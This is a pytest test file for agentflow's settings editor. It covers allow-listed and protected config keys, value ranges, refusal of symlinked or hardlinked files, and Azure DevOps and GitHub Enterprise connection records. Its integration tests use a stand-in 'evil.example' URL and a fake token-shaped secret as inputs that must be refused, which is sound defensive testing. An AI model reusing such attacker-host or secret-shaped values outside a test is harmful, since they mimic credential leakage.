def test_the_user_form_holds_the_allow_list_and_nothing_else():
    from agentflow import layers

    fields = _user_fields()
    assert set(fields) == set(config_edit.USER_FIELD_KEYS)
    for key, item in fields.items():
        assert any(len(p.split(".")) == len(key) and all(s in ("*", k) for s, k in zip(p.split("."), key))
                   for p in layers.USER_KEYS), key
        assert ".".join(key) not in ("hitl.notify", "agents.claude.user_settings", "dashboard.host")
        protected = [p for p in config_edit._PROTECTED_KEYS if key[:len(p.split("."))] == tuple(p.split("."))]
        assert protected in ([], ["workspace"]), (key, protected)
        assert item["target"] == "user" and item["optional"] is True
        if key[0] == "workspace" and key[1] in layers.WORKSPACE_LISTS:
            assert item["lines"] is True
    assert {key for key in fields if key[0] == "agents"} == {("agents", "claude", "models"), ("agents", "codex", "models")}


def test_the_cap_and_the_digest_save_to_the_user_file():
    from agentflow import layers

    fields = _user_fields()
    assert fields[("workspace", "max_active_runs")]["kind"] == "int"
    assert (fields[("workspace", "max_active_runs")]["min"], fields[("workspace", "max_active_runs")]["max"]) == (1, 64)
    assert fields[("workspace", "digest")]["kind"] == "bool"
    _user_save((["workspace", "max_active_runs"], 3), (["workspace", "digest"], True))
    path = layers.user_config_path()
    assert yaml.safe_load(path.read_text(encoding="utf-8")) == {"workspace": {"max_active_runs": 3, "digest": True}}
    for bad in (0, 65, True, "3"):
        with pytest.raises(config_edit.EditError):
            _user_propose((["workspace", "max_active_runs"], bad))
    _user_save((["workspace", "max_active_runs"], None))
    assert yaml.safe_load(path.read_text(encoding="utf-8")) == {"workspace": {"digest": True}}


def test_the_depth_saves_to_the_user_file():
    from agentflow import layers

    fields = _user_fields()
    field = fields[("workspace", "depth")]
    assert (field["kind"], field["min"], field["max"]) == ("int", 1, 4)
    _user_save((["workspace", "depth"], 3))
    path = layers.user_config_path()
    assert yaml.safe_load(path.read_text(encoding="utf-8")) == {"workspace": {"depth": 3}}
    for bad in (0, 5, True, "3"):
        with pytest.raises(config_edit.EditError):
            _user_propose((["workspace", "depth"], bad))
    _user_save((["workspace", "depth"], None))
    assert yaml.safe_load(path.read_text(encoding="utf-8")) in (None, {}, {"workspace": {}})


def test_the_default_repository_saves_to_the_user_file():
    from agentflow import layers

    field = _user_fields()[("workspace", "default")]
    assert field["kind"] == "text" and field["target"] == "user"
    _user_save((["workspace", "default"], "~/code/app"))
    path = layers.user_config_path()
    assert yaml.safe_load(path.read_text(encoding="utf-8")) == {"workspace": {"default": "~/code/app"}}
    assert config_edit.user_sha256() == config_edit.read_user(path)[1]
    for bad in ("code/app", "~bob/app", "", 3, ["~/a"]):
        with pytest.raises(config_edit.EditError):
            _user_propose((["workspace", "default"], bad))
    _user_save((["workspace", "default"], None))
    assert yaml.safe_load(path.read_text(encoding="utf-8")) in (None, {}, {"workspace": {}})


def test_a_missing_user_file_is_an_empty_form_and_the_first_save_creates_it_private(tmp_path):
    import hashlib
    import stat

    from agentflow import layers

    p = layers.user_config_path()
    assert not p.parent.exists()
    assert config_edit.read_user(p) == ("", hashlib.sha256(b"").hexdigest(), False)
    data = config_edit.user_form_fields()
    assert data["exists"] is False and data["editable"] is True and data["error"] is None
    root = tmp_path / "code"
    root.mkdir()
    _user_save((["workspace", "roots"], [str(root)]))
    assert p.is_file() and stat.S_IMODE(p.stat().st_mode) == 0o600
    assert yaml.safe_load(p.read_text(encoding="utf-8")) == {"workspace": {"roots": [str(root)]}}
    assert config_edit.user_form_fields()["exists"] is True
    assert _user_fields()[("workspace", "roots")]["source"] == "user"


def test_a_commented_out_workspace_block_takes_a_new_root(tmp_path):
    from agentflow import layers

    root = tmp_path / "code"
    root.mkdir()
    p = layers.user_config_path()
    p.parent.mkdir(parents=True)
    p.write_text("hitl:\n  notify: [desktop]  # mine\nworkspace:\n  # roots:\n  #   - ~/old\n", encoding="utf-8")
    _user_save((["workspace", "roots"], [str(root)]))
    text = p.read_text(encoding="utf-8")
    assert yaml.safe_load(text) == {"hitl": {"notify": ["desktop"]}, "workspace": {"roots": [str(root)]}}
    assert "# mine" in text and "# roots:" in text
    p.write_text("", encoding="utf-8")
    _user_save((["workspace", "roots"], [str(root)]))
    assert yaml.safe_load(p.read_text(encoding="utf-8")) == {"workspace": {"roots": [str(root)]}}


@pytest.mark.parametrize("key", [["hitl", "notify"], ["agents", "claude", "user_settings"], ["dashboard", "host"],
                                 ["gates", "unit"], ["workspace"], ["agents", "mine", "models"]])
def test_keys_outside_the_allow_list_are_refused_and_change_nothing(key):
    p = _user_file({"dashboard": {"done_shown": 20}})
    before = p.read_bytes()
    with pytest.raises(Refused):
        _user_propose((key, ["x"] if key[-1] == "notify" else True))
    assert p.read_bytes() == before


def test_a_new_root_must_be_an_existing_folder_and_an_old_one_may_be_gone(tmp_path):
    existing = tmp_path / "code"
    existing.mkdir()
    p = _user_file({"workspace": {"roots": ["/gone"]}})
    _user_save((["dashboard", "done_shown"], 20))
    _user_save((["workspace", "roots"], ["/gone", str(existing)]))
    assert yaml.safe_load(p.read_text(encoding="utf-8"))["workspace"]["roots"] == ["/gone", str(existing)]
    before = p.read_bytes()
    with pytest.raises(EditError, match="not a folder"):
        _user_propose((["workspace", "roots"], ["/gone", "/nope"]))
    for bad in ("code", "~bob/x"):
        with pytest.raises(EditError, match="absolute path"):
            _user_propose((["workspace", "roots"], [bad]))
    assert p.read_bytes() == before


def test_a_stale_base_is_a_conflict_for_the_user_file():
    p = _user_file({"dashboard": {"done_shown": 20}})
    with pytest.raises(Conflict):
        config_edit.propose_user("0" * 64, [{"key": ["dashboard", "done_shown"], "value": 30}])
    proposal = _user_propose((["dashboard", "done_shown"], 30))
    p.write_text(p.read_text(encoding="utf-8") + "# edited by hand\n", encoding="utf-8")
    with pytest.raises(Conflict):
        config_edit.save_user(proposal)
    assert yaml.safe_load(p.read_text(encoding="utf-8")) == {"dashboard": {"done_shown": 20}}


def test_a_symlinked_or_hardlinked_user_file_is_shown_read_only_and_never_written(tmp_path):
    from agentflow import layers

    p = layers.user_config_path()
    p.parent.mkdir(parents=True)
    real = tmp_path / "real.yaml"
    real.write_text("dashboard: {done_shown: 20}\n", encoding="utf-8")
    p.symlink_to(real)
    data = config_edit.user_form_fields()
    assert data["editable"] is False and "symlink" in data["error"]
    with pytest.raises(EditError, match="symlink"):
        config_edit.propose_user(config_edit.sha256(real.read_text(encoding="utf-8")),
                                 [{"key": ["dashboard", "done_shown"], "value": 30}])
    p.unlink()
    os.link(real, p)
    data = config_edit.user_form_fields()
    assert data["editable"] is False and "hardlink" in data["error"]
    with pytest.raises(EditError, match="hardlink"):
        config_edit.propose_user(config_edit.sha256(real.read_text(encoding="utf-8")),
                                 [{"key": ["dashboard", "done_shown"], "value": 30}])
    assert real.read_text(encoding="utf-8") == "dashboard: {done_shown: 20}\n"
    # a folder at the file's path: not a regular file, shown read only, and no descriptor is left open
    p.unlink()
    p.mkdir()
    fds = len(os.listdir("/dev/fd"))
    data = config_edit.user_form_fields()
    assert data["editable"] is False and "not a regular file" in data["error"]
    with pytest.raises(EditError, match="not a regular file"):
        config_edit.read_user(p)
    assert len(os.listdir("/dev/fd")) == fds
    p.rmdir()
    # a symlinked `agentflow` folder: the save refuses it and the link's target is untouched
    p.parent.rmdir()
    target = tmp_path / "elsewhere"
    target.mkdir()
    p.parent.symlink_to(target, target_is_directory=True)
    proposal = config_edit.Proposal(config_edit.sha256(""), "dashboard: {done_shown: 30}\n", "diff")
    with pytest.raises(EditError):
        config_edit.save_user(proposal)
    assert list(target.iterdir()) == []
    assert config_edit.user_form_fields()["editable"] is False


def test_an_unparseable_user_file_is_read_only_and_a_loadable_fix_is_accepted(tmp_path):
    from agentflow import layers

    p = layers.user_config_path()
    p.parent.mkdir(parents=True)
    p.write_text("::: [\n", encoding="utf-8")
    data = config_edit.user_form_fields()
    assert data["editable"] is False and data["error"]
    existing = tmp_path / "code"
    existing.mkdir()
    p.write_text("workspace: {roots: [code]}\n", encoding="utf-8")
    data = config_edit.user_form_fields()
    assert data["editable"] is True and "workspace.roots" in data["error"]
    _user_save((["workspace", "roots"], [str(existing)]))
    assert layers.load_user_settings().workspace.roots == (str(existing),)
    assert config_edit.user_form_fields()["error"] is None


def test_a_user_edit_that_breaks_a_live_pack_is_an_error_naming_it(tmp_path):
    from conftest import SPARSE_PACK

    a = tmp_path / "a" / ".agentflow" / "config.yaml"
    a.parent.mkdir(parents=True)
    a.write_text(yaml.safe_dump({**SPARSE_PACK, "agents": {**SPARSE_PACK["agents"], "codex": None}}), encoding="utf-8")
    assert "codex" not in load_config(a).agents  # pack A loads on its own, with no codex agent
    b = tmp_path / "b" / ".agentflow" / "config.yaml"
    b.parent.mkdir(parents=True)
    b.write_text(yaml.safe_dump({**SPARSE_PACK, "version": 99}), encoding="utf-8")
    with pytest.raises(ConfigError):
        load_config(b)  # pack B is already broken: it blocks nothing
    p = _user_file({"dashboard": {"done_shown": 20}})
    before = p.read_bytes()
    proposal = _user_propose((["agents", "codex", "models"], {"build": "x"}), packs=[("A", a), ("B", b)])
    assert len(proposal.errors) == 1, proposal.errors
    said = f"{proposal.errors[0].path}: {proposal.errors[0].message}"
    assert "A:" in said and ".config-check-" not in said and str(p) in said
    with pytest.raises(EditError):
        config_edit.save_user(proposal)
    assert p.read_bytes() == before
    assert not [f for f in p.parent.iterdir() if f.name.startswith(".config-")]
    assert not _user_propose((["agents", "claude", "models"], {"build": "opus"}), packs=[("A", a), ("B", b)]).errors


def _refused_naming(proposal: config_edit.Proposal, name: str, key: str) -> str:
    """The one error a user edit gets in the live pack `name`, at `key`; it never names the temporary file."""
    assert len(proposal.errors) == 1, proposal.errors
    issue = proposal.errors[0]
    said = f"{issue.path}: {issue.message}"
    assert issue.path == key and issue.message.startswith(f"{name}: ") and ".config-check-" not in said, said
    return said


def test_a_user_soft_budget_over_the_hard_limit_fails_validate_and_is_refused_naming_the_repository(sparse_repo):
    from agentflow.config_validate import validate

    pack_path = sparse_repo / ".agentflow" / "config.yaml"
    p = _user_file({"dashboard": {"done_shown": 20}})
    before = p.read_bytes()
    assert not [i for i in validate(load_config(pack_path), sparse_repo) if i.level == "error"]
    packs = [("billing", pack_path, sparse_repo)]
    proposal = _user_propose((["defaults", "run_budget_usd"], 100), packs=packs)
    assert "below run_budget_usd" in _refused_naming(proposal, "billing", "defaults.run_budget_hard_usd")
    with pytest.raises(EditError):
        config_edit.save_user(proposal)
    assert p.read_bytes() == before
    assert not [f for f in p.parent.iterdir() if f.name.startswith(".config-")]
    assert not _user_propose((["defaults", "run_budget_usd"], 100), (["defaults", "run_budget_hard_usd"], 150),
                             packs=packs).errors


def test_a_user_five_hour_soft_over_the_hard_mark_fails_validate_and_is_refused_naming_the_repository(sparse_repo):
    pack_path = sparse_repo / ".agentflow" / "config.yaml"
    p = _user_file({"dashboard": {"done_shown": 20}})
    before = p.read_bytes()
    packs = [("billing", pack_path, sparse_repo)]
    proposal = _user_propose((["usage", "five_hour_soft"], 0.95), packs=packs)
    assert "below five_hour_hard" in _refused_naming(proposal, "billing", "usage.five_hour_soft")
    with pytest.raises(EditError):
        config_edit.save_user(proposal)
    assert p.read_bytes() == before
    assert not _user_propose((["usage", "five_hour_soft"], 0.95), (["usage", "five_hour_hard"], 0.98),
                             packs=packs).errors


def test_a_validate_error_a_live_pack_already_has_blocks_nothing_but_a_new_one_still_does(sparse_repo):
    from conftest import SPARSE_PACK

    pack_path = sparse_repo / ".agentflow" / "config.yaml"
    pack_path.write_text(yaml.safe_dump({**SPARSE_PACK, "defaults": {"run_budget_hard_usd": 10}}),
                         encoding="utf-8")  # below the engine's soft budget: validate fails here today
    _user_file({"dashboard": {"done_shown": 20}})
    packs = [("billing", pack_path, sparse_repo)]
    assert not _user_propose((["defaults", "run_budget_usd"], 30), packs=packs).errors  # the same error, reworded
    _refused_naming(_user_propose((["usage", "five_hour_soft"], 0.95), packs=packs), "billing", "usage.five_hour_soft")


def test_the_pack_form_says_each_field_saves_to_the_pack(sparse_repo):
    path = _sparse(sparse_repo)
    assert all(f["target"] == "project" for f in _fields(path).values())
    _user_file({"dashboard": {"done_shown": 20}})
    shown = _fields(path)[("dashboard", "done_shown")]
    assert "user config" in shown["readonly"] and "Your settings" in shown["hint"]
    assert "hint" not in _fields(path)[("dashboard", "port")]


def test_clearing_a_user_field_removes_the_key_and_the_engine_decides_again():
    p = _user_file({"agents": {"claude": {"models": {"build": "opus"}}}, "dashboard": {"done_shown": 20}})
    assert _user_fields()[("agents", "claude", "models")]["value"]["build"] == "opus"
    _user_save((["agents", "claude", "models"], None), (["dashboard", "done_shown"], None))
    assert (yaml.safe_load(p.read_text(encoding="utf-8")) or {}) == {}  # no empty block is left behind
    models = _user_fields()[("agents", "claude", "models")]
    assert models["source"] == "engine" and models["value"]["build"] == "sonnet"
    big = {f"role{i}": "m" * 400 for i in range(400)}  # a text past the byte cap would never be read again
    with pytest.raises(EditError, match="bytes"):
        _user_propose((["agents", "codex", "models"], big))


def test_graph_share_is_protected(shipped):
    assert "graph.share" in config_edit._PROTECTED_KEYS
    with pytest.raises(Refused):
        form(shipped, (["graph", "share"], "none"))


def test_precedent_is_protected(shipped):
    assert "autonomy.precedent" in config_edit._PROTECTED_KEYS
    with pytest.raises(Refused):
        form(shipped, (["autonomy", "precedent"], "observe"))


def test_settings_cannot_set_precedent_auto(shipped):
    with pytest.raises(Refused):
        form(shipped, (["autonomy", "precedent"], "auto"))


def test_precedent_max_age_days_field(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    field = fields[("graph", "precedent_max_age_days")]
    assert field["kind"] == "int" and field["min"] == 1 and field["max"] == 3650
    comments = shipped.read_text(encoding="utf-8").count("#")
    proposal = form(shipped, (["graph", "precedent_max_age_days"], 90))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).graph.precedent_max_age_days == 90
    assert shipped.read_text(encoding="utf-8").count("#") == comments  # the pack's comments are kept
    with pytest.raises(EditError):
        form(shipped, (["graph", "precedent_max_age_days"], 0))
    with pytest.raises(EditError):
        form(shipped, (["graph", "precedent_max_age_days"], 3651))


def test_ci_auto_merge_is_protected(shipped):
    assert "ci.auto_merge" in config_edit._PROTECTED_KEYS
    with pytest.raises(Refused):
        form(shipped, (["ci", "auto_merge"], ["bug"]))


def test_ci_keep_mergeable_is_protected(shipped):
    assert "ci.keep_mergeable" in config_edit._PROTECTED_KEYS
    with pytest.raises(Refused):
        form(shipped, (["ci", "keep_mergeable"], ["feature"]))


def test_merge_door_keys_are_protected(shipped):
    for key, value in (("max_revert_rate", 0.5), ("auto_merge_exclude", ["deploy/**"])):
        assert f"ci.{key}" in config_edit._PROTECTED_KEYS
        with pytest.raises(Refused):
            form(shipped, (["ci", key], value))


def test_ci_merge_method_field(shipped):
    shipped.write_text(SHIPPED.replace("  sync_rounds:", "  merge_method: squash  # how the PR merges\n  sync_rounds:", 1),
                       encoding="utf-8")
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    field = fields[("ci", "merge_method")]
    assert field["kind"] == "enum" and field["options"] == ["merge", "squash", "rebase"]
    proposal = form(shipped, (["ci", "merge_method"], "rebase"))
    assert not proposal.errors, proposal.errors
    assert changed_lines(proposal.diff) == ["-  merge_method: squash  # how the PR merges",
                                            "+  merge_method: rebase  # how the PR merges"]
    config_edit.save(shipped, proposal)
    assert load_config(shipped).ci["merge_method"] == "rebase"
    assert "# how the PR merges" in shipped.read_text(encoding="utf-8")
    with pytest.raises(EditError, match="merge, squash, rebase"):
        form(shipped, (["ci", "merge_method"], "admin"))


def test_workspace_graph_and_refresh_are_on_the_user_form():
    assert ("workspace", "graph") in config_edit.USER_FIELD_KEYS
    assert ("workspace", "graph_refresh") in config_edit.USER_FIELD_KEYS
    form_sections = config_edit.user_form_fields()["sections"]
    across = next(s for s in form_sections if s["title"] == "Across repositories")
    keys = [tuple(f["key"]) for f in across["fields"]]
    assert ("workspace", "graph") in keys and ("workspace", "graph_refresh") in keys
    fields = _user_fields()
    assert fields[("workspace", "graph")]["kind"] == "bool"
    assert fields[("workspace", "graph_refresh")]["kind"] == "enum"
    assert fields[("workspace", "graph_refresh")]["options"] == ["auto", "off"]
    assert fields[("workspace", "graph_refresh")]["present"] is False  # empty: the default, `auto`


def test_workspace_graph_and_refresh_save_to_the_user_file():
    from agentflow import layers

    _user_save((["workspace", "graph"], True), (["workspace", "graph_refresh"], "off"))
    path = layers.user_config_path()
    assert yaml.safe_load(path.read_text(encoding="utf-8")) == {"workspace": {"graph": True, "graph_refresh": "off"}}
    got = layers.load_user_settings(path).workspace
    assert (got.graph, got.graph_refresh) == (True, "off")
    before = path.read_text(encoding="utf-8")
    with pytest.raises(config_edit.EditError):
        _user_propose((["workspace", "graph_refresh"], "sometimes"))
    assert path.read_text(encoding="utf-8") == before


def test_gate_timeout_and_report_are_protected(shipped):
    _, sha = config_edit.read(shipped)
    old = 'floor:        {run: "true"}'
    assert old in SHIPPED
    for extra in ('timeout_min: 90', 'report: build/junit.xml'):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED.replace(old, f'floor:        {{run: "true", {extra}}}', 1),
                                repo=REPO)


def test_verify_block_is_protected(shipped):
    assert "verify" in config_edit._PROTECTED_KEYS
    assert any(key[0] == "verify" for key in _rows(config_edit.form_fields(shipped)))
    _, sha = config_edit.read(shipped)
    for block in ("verify: {evidence: ci, ci_checks: [tests]}\n", "verify: {ci_paths: []}\n", "verify: {ci_checks: [x]}\n"):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED + block, repo=REPO)
    with pytest.raises(Refused):  # the form has no field for any of the three keys
        form(shipped, (["verify", "evidence"], "ci"))


def test_the_repository_lists_stay_empty_unless_a_scan_key_changes(monkeypatch):
    proposal = _user_propose((["dashboard", "port"], 8123))
    assert (proposal.repos, proposal.as_dict()["repos_added"], proposal.as_dict()["repos_dropped"]) == (([], []), [], [])
    error = config_edit.Issue("error", "workspace.depth", "refused")
    monkeypatch.setattr(config_edit, "_check_user_text", lambda path, text, packs: [error])
    proposal = _user_propose((["workspace", "depth"], 2))
    assert proposal.errors and proposal.repos == ([], [])


def test_a_scan_key_change_lists_the_repositories_it_adds_and_drops(tmp_path, monkeypatch):
    from agentflow.tests.test_repo_set import make_repo

    home = tmp_path / "home"
    make_repo(home / "code", "a")
    make_repo(home / "code" / "x", "deep", with_pack=False)
    monkeypatch.setenv("HOME", str(home))
    proposal = _user_propose((["workspace", "roots"], ["~/code"]))
    assert proposal.repos == (["~/code/a", "~/code/x/deep"], [])
    _user_save((["workspace", "roots"], ["~/code"]))
    assert _user_propose((["workspace", "depth"], 1)).repos == ([], ["~/code/x/deep"])
    assert _user_propose((["workspace", "roots"], None)).repos == ([], ["~/code/a", "~/code/x/deep"])
    broken = {"workspace": {"roots": [7]}}  # a current file that does not load counts as holding nothing
    change = [{"key": ["workspace", "roots"], "value": ["~/code"]}]
    assert config_edit._repo_changes(broken, {"workspace": {"roots": ["~/code"]}}, change, []) == (
        ["~/code/a", "~/code/x/deep"], [])


def test_the_pack_form_answer_has_no_repository_lists(shipped):
    answer = form(shipped, (["defaults", "run_budget_usd"], 5)).as_dict()
    assert "repos_added" not in answer and "repos_dropped" not in answer


# --------------------------------------------------------------------------- append_calls (the one writer of workspace.calls)


def _calls_file(tmp_path: Path, text: str | None) -> Path:
    path = tmp_path / "home" / "agentflow" / "config.yaml"
    path.parent.mkdir(parents=True)
    if text is not None:
        path.write_text(text, encoding="utf-8")
    return path


def test_append_calls_adds_and_reports_already_there(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    user = _calls_file(tmp_path, "workspace:\n  calls:\n    - web -> api  # kept comment\n")
    assert config_edit.append_calls(["gateway -> bff", "web -> api"], user) == (("gateway -> bff",), ("web -> api",))
    text = user.read_text(encoding="utf-8")
    assert "# kept comment" in text and "gateway -> bff" in text
    assert yaml.safe_load(text) == {"workspace": {"calls": ["web -> api", "gateway -> bff"]}}
    assert config_edit.append_calls(["gateway -> bff"], user) == ((), ("gateway -> bff",))
    assert user.read_text(encoding="utf-8") == text  # nothing new: nothing written


def test_append_calls_normalises_before_it_compares(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    user = _calls_file(tmp_path, "workspace:\n  calls:\n    - web -> api\n")
    assert config_edit.append_calls(["web->api", "a -> b", "a->b"], user) == (("a -> b",), ("web->api", "a->b"))
    assert yaml.safe_load(user.read_text(encoding="utf-8"))["workspace"]["calls"] == ["web -> api", "a -> b"]


def test_append_calls_creates_the_list_and_the_file(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    user = _calls_file(tmp_path, "dashboard:\n  port: 8123  # mine\n")
    assert config_edit.append_calls(["a -> b"], user) == (("a -> b",), ())
    text = user.read_text(encoding="utf-8")
    assert "# mine" in text
    assert yaml.safe_load(text) == {"dashboard": {"port": 8123}, "workspace": {"calls": ["a -> b"]}}
    fresh = _calls_file(tmp_path / "x", None)
    assert config_edit.append_calls(["c -> d"], fresh) == (("c -> d",), ())
    assert yaml.safe_load(fresh.read_text(encoding="utf-8")) == {"workspace": {"calls": ["c -> d"]}}


def test_append_calls_is_all_or_nothing(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    original = "workspace:\n  calls:\n    - web -> api\n"
    user = _calls_file(tmp_path, original)
    with pytest.raises(EditError, match="line 2") as caught:
        config_edit.append_calls(["a -> b", "not a line"], user)
    assert "not a line" not in str(caught.value)  # the position, never the text
    for bad in ("a -> a", "a ->", "a -> b -> c", "a -> b\nc -> d", ""):
        with pytest.raises(EditError, match="line 1"):
            config_edit.append_calls([bad], user)
    assert user.read_text(encoding="utf-8") == original


def test_append_calls_refuses_past_the_entry_cap(tmp_path, monkeypatch):
    from agentflow import layers

    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    monkeypatch.setattr(layers, "MAX_WORKSPACE_ENTRIES", 2)
    user = _calls_file(tmp_path, "workspace:\n  calls:\n    - a -> b\n")
    assert config_edit.append_calls(["c -> d"], user) == (("c -> d",), ())
    before = user.read_text(encoding="utf-8")
    with pytest.raises(EditError, match="at most 2"):
        config_edit.append_calls(["e -> f"], user)
    assert user.read_text(encoding="utf-8") == before


@pytest.mark.parametrize("name", ["AGENTFLOW_RUN", "AGENTFLOW_GRAPH_SNAPSHOT"])
def test_append_calls_refuses_inside_a_run(tmp_path, monkeypatch, name):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    monkeypatch.setenv(name, "x")
    user = _calls_file(tmp_path, "workspace:\n  calls:\n    - a -> b\n")
    before = user.read_text(encoding="utf-8")
    with pytest.raises(Refused):
        config_edit.append_calls(["c -> d"], user)
    assert user.read_text(encoding="utf-8") == before


def test_append_calls_never_follows_a_symlinked_user_file(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    target = tmp_path / "elsewhere.yaml"
    target.write_text("workspace:\n  calls:\n    - a -> b\n", encoding="utf-8")
    link = tmp_path / "home" / "agentflow" / "config.yaml"
    link.parent.mkdir(parents=True)
    link.symlink_to(target)
    with pytest.raises(EditError, match="symlink"):
        config_edit.append_calls(["c -> d"], link)
    assert target.read_text(encoding="utf-8") == "workspace:\n  calls:\n    - a -> b\n"


def test_append_calls_leaves_the_settings_page_refusing_calls(tmp_path, monkeypatch):
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    monkeypatch.delenv("AGENTFLOW_GRAPH_SNAPSHOT", raising=False)
    user = _calls_file(tmp_path, None)
    config_edit.append_calls(["a -> b"], user)
    with pytest.raises(Refused):
        _user_propose((["workspace", "calls"], ["c -> d"]), path=user)


# --------------------------------------------------------------------------- Your settings: Integrations

_ORG_URL = "https://dev.azure.com/acme"
_CLASSIC_PAT = "abcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrst"  # 52 characters of [a-z2-7]


def _user_text(path: Path | None = None) -> str:
    from agentflow import layers

    return (path or layers.user_config_path()).read_text(encoding="utf-8")


def test_user_toggle_github_and_azure():
    from agentflow import layers

    assert {("github", "enabled"), ("azure_devops", "enabled"), ("azure_devops", "connections")} <= {*config_edit.USER_FIELD_KEYS}
    fields = _user_fields()
    assert fields[("github", "enabled")]["kind"] == "bool"
    assert fields[("azure_devops", "connections")]["kind"] == "records"
    _user_save((["azure_devops", "enabled"], True), (["github", "enabled"], False))
    assert yaml.safe_load(_user_text()) == {"azure_devops": {"enabled": True}, "github": {"enabled": False}}
    settings = layers.load_user_settings(layers.user_config_path())
    assert layers.switch_values({"github": settings.github, "azure_devops": settings.azure_devops}) == (False, True, False, False, False)
    _user_save((["github", "enabled"], True), (["azure_devops", "enabled"], False))
    assert yaml.safe_load(_user_text()) == {"azure_devops": {"enabled": False}, "github": {"enabled": True}}
    with pytest.raises(EditError):
        _user_propose((["github", "enabled"], "yes"))


def test_user_both_off_refused():
    from agentflow import integrations

    path = _user_file({"azure_devops": {"enabled": True}, "github": {"enabled": True}})
    before = _user_text(path)
    with pytest.raises(Refused) as caught:  # azure is on and github goes off: fine; then the last one cannot
        _user_propose((["github", "enabled"], False), (["azure_devops", "enabled"], False), path=path)
    assert str(caught.value) == integrations.BOTH_OFF
    _user_save((["github", "enabled"], False), path=path)
    with pytest.raises(Refused) as caught:
        _user_propose((["azure_devops", "enabled"], False), path=path)
    assert str(caught.value) == integrations.BOTH_OFF
    assert _user_text(path) != before  # only the first save wrote
    assert yaml.safe_load(_user_text(path)) == {"azure_devops": {"enabled": True}, "github": {"enabled": False}}


def test_user_connections_field_saves_az_cli():
    conns = [{"url": "https://dev.azure.com/contoso", "token": "az_cli"}]
    _user_save((["azure_devops", "connections"], conns))
    saved = yaml.safe_load(_user_text())
    assert saved["azure_devops"]["connections"] == conns
    assert saved["azure_devops"]["connections"][0]["token"] == "az_cli"
    assert set(saved) == {"azure_devops"} and set(saved["azure_devops"]) == {"connections"}


def test_user_connections_field():
    good = [{"url": _ORG_URL}, {"url": "https://dev.azure.com/acme/Web", "token": "env:ADO_TOKEN", "git_auth": "pat"}]
    _user_save((["azure_devops", "connections"], good))
    from agentflow import layers

    assert yaml.safe_load(_user_text())["azure_devops"]["connections"] == good
    assert _user_fields()[("azure_devops", "connections")]["value"] == good
    assert layers.load_user_settings(layers.user_config_path()).azure_devops["connections"] == good
    _user_save((["azure_devops", "connections"], None))
    assert "connections" not in _user_text()
    before = _user_text()

    long_url = "https://evil.example/" + "x" * 300
    with pytest.raises(Refused) as caught:
        _user_propose((["azure_devops", "connections"], [{"url": long_url}]))
    assert "azure_devops.connections[0].url" in str(caught.value)
    assert "x" * 80 not in str(caught.value)
    with pytest.raises(Refused):
        _user_propose((["azure_devops", "connections"], [{"url": _ORG_URL}] * 33))
    with pytest.raises(Refused):
        _user_propose((["azure_devops", "connections"], [{"url": _ORG_URL, "pat": "hunter2"}]))
    with pytest.raises(Refused):
        _user_propose((["azure_devops", "connections"], "not a list"))
    with pytest.raises(Refused):
        _user_propose((["azure_devops", "connections"], ["https://dev.azure.com/acme"]))
    with pytest.raises(Refused) as caught:
        _user_propose((["azure_devops", "connections"], [{"url": _ORG_URL, "token": _CLASSIC_PAT}]))
    assert "azure_devops.connections[0].token" in str(caught.value)
    assert _CLASSIC_PAT not in str(caught.value)
    with pytest.raises(Refused) as caught:  # a PAT-shaped value anywhere in the candidate, not only in the records
        _user_propose((["workspace", "default"], _CLASSIC_PAT))
    assert "workspace.default" in str(caught.value) and _CLASSIC_PAT not in str(caught.value)
    assert _user_text() == before


_GHE_ENTRY = {"hostname": "ghe.acme.example", "organization": "acme", "token": "keychain"}


def test_ghe_keys_are_drawn_user_fields():
    fields = _user_fields()
    for key in (("github_enterprise", "enabled"), ("github_enterprise", "connections")):
        assert key in config_edit.USER_FIELD_KEYS
        assert "hidden" not in fields[key]
    assert fields[("github_enterprise", "connections")]["kind"] == "records"
    assert fields[("github_enterprise", "connections")]["fields"] == ["hostname", "organization", "token", "git_auth"]
    assert "hidden" not in fields[("github", "enabled")]
    assert "hidden" not in fields[("azure_devops", "connections")]


def test_ghe_connections_save_refuses_a_bad_entry():
    before = _user_text(_user_file({}))
    with pytest.raises(Refused) as caught:
        _user_propose((["github_enterprise", "connections"],
                       [{"hostname": "github.com", "organization": "f", "token": "keychain"}]))
    assert str(caught.value) == ("github_enterprise.connections[0].hostname names GitHub itself; "
                                 "use the GitHub integration")
    with pytest.raises(Refused) as caught:
        _user_propose((["github_enterprise", "connections"], [{**_GHE_ENTRY, "organization": _CLASSIC_PAT}]))
    assert "github_enterprise.connections[0]" in str(caught.value)
    assert _CLASSIC_PAT not in str(caught.value)
    assert _user_text() == before


def test_ghe_connections_save_accepts_a_complete_entry():
    proposal = _user_propose((["github_enterprise", "connections"], [{**_GHE_ENTRY, "git_auth": "token"}]))
    assert "ghe.acme.example" in proposal.text
    assert yaml.safe_load(proposal.text)["github_enterprise"]["connections"][0]["organization"] == "acme"
    assert proposal.errors == []


